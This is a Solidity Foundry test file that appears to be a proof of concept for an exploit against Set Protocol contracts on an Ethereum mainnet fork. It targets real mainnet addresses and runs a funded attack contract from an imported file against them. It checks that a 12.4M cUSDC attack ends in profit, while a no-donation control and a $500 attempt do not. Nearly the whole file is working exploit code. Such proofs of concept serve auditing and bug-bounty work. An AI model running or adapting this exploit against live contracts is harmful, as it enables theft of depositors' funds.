// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../src/Attack.sol";

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function prank(address msgSender) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
}

contract NoDonationAttack {
    address constant CORE = 0xf55186CC537E7067EA616F2aaE007b4427a120C8;
    address constant VAULT = 0x5B67871C3a857dE81A1ca0f9F7945e5670D986Dc;
    address constant TRANSFER_PROXY = 0x882d80D3a191859d64477eb78Cca46599307ec1C;
    address constant CUSDC = 0x39AA39c021dfbaE8faC545936693aC917d5E7563;
    address constant RSET = 0xB32c960c46f28059C2B5F1C3eCC2b9DD77aB0aA0;
    address constant BASESET = 0x8eC8CC152af1E680D5ee6D475AA6fcC866191984;
    uint256 public startCusdc;
    uint256 public endCusdc;
    function attack(uint256 cusdcAmount) external {
        startCusdc = IERC20(CUSDC).balanceOf(address(this));
        IRebalancingSetToken(RSET).actualizeFee();
        uint256 baseUnit = ISetToken(BASESET).getUnits()[0];
        uint256 baseN = ISetToken(BASESET).naturalUnit();
        uint256 n = cusdcAmount / baseUnit;
        uint256 qtyBase = n * baseN;
        IERC20(CUSDC).approve(TRANSFER_PROXY, type(uint256).max);
        ICore(CORE).issue(BASESET, qtyBase);
        uint256 u = IRebalancingSetToken(RSET).unitShares();
        uint256 N = IRebalancingSetToken(RSET).naturalUnit();
        uint256 k = qtyBase / u;
        uint256 q = k * N;
        IERC20(BASESET).approve(TRANSFER_PROXY, type(uint256).max);
        ICore(CORE).issue(RSET, q);
        ICore(CORE).redeem(RSET, q);
        uint256 baseInt = IVault(VAULT).getOwnerBalance(BASESET, address(this));
        ICore(CORE).withdraw(BASESET, baseInt);
        uint256 totalBase = IERC20(BASESET).balanceOf(address(this));
        uint256 redeemQty = (totalBase / baseN) * baseN;
        ICore(CORE).redeem(BASESET, redeemQty);
        uint256 cInt = IVault(VAULT).getOwnerBalance(CUSDC, address(this));
        ICore(CORE).withdraw(CUSDC, cInt);
        endCusdc = IERC20(CUSDC).balanceOf(address(this));
    }
}

contract ForkProof {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant CORE = 0xf55186CC537E7067EA616F2aaE007b4427a120C8;
    address constant VAULT = 0x5B67871C3a857dE81A1ca0f9F7945e5670D986Dc;
    address constant CUSDC = 0x39AA39c021dfbaE8faC545936693aC917d5E7563;
    address constant RSET = 0xB32c960c46f28059C2B5F1C3eCC2b9DD77aB0aA0;
    address constant BASESET = 0x8eC8CC152af1E680D5ee6D475AA6fcC866191984;
    address constant CUSDC_HOLDER = 0xAa2CF7b20e7f166b5C345e1C701394513949bd10;
    event log_named_uint(string key, uint256 val);

    function setUp() public {
        vm.createSelectFork(vm.envString("RPC_URL"), 26682328);
    }

    function test_exploit_large() public {
        require(block.chainid == 1, "chain");
        Attack atk = new Attack();
        uint256 capital = 12_400_000e8;
        vm.prank(CUSDC_HOLDER);
        require(IERC20(CUSDC).transfer(address(this), capital), "fund");
        IERC20(CUSDC).approve(address(atk), capital);
        atk.attack(capital, 0);
        uint256 endBal = IERC20(CUSDC).balanceOf(address(this));
        emit log_named_uint("exploit_start_cUSDC", capital);
        emit log_named_uint("exploit_end_cUSDC", endBal);
        require(endBal > capital, "exploit not profitable");
    }

    function test_control_noDonation_noProfit() public {
        NoDonationAttack ctl = new NoDonationAttack();
        uint256 capital = 12_400_000e8;
        vm.prank(CUSDC_HOLDER);
        require(IERC20(CUSDC).transfer(address(ctl), capital), "fund control");
        ctl.attack(capital);
        emit log_named_uint("controlStart", ctl.startCusdc());
        emit log_named_uint("controlEnd", ctl.endCusdc());
        require(ctl.endCusdc() <= ctl.startCusdc(), "unexpected control profit");
    }

    function test_500usd_attempt_reverts() public {
        Attack small = new Attack();
        uint256 raw500 = 1_974_465_191_266;
        vm.prank(CUSDC_HOLDER);
        require(IERC20(CUSDC).transfer(address(this), raw500), "fund small");
        IERC20(CUSDC).approve(address(small), raw500);
        (bool ok,) = address(small).call(abi.encodeWithSignature("attack(uint256,uint256)", raw500, uint256(0)));
        emit log_named_uint("500_attempt_success_flag", ok ? 1 : 0);
        require(!ok, "$500 attempt should revert as loss");
    }
}
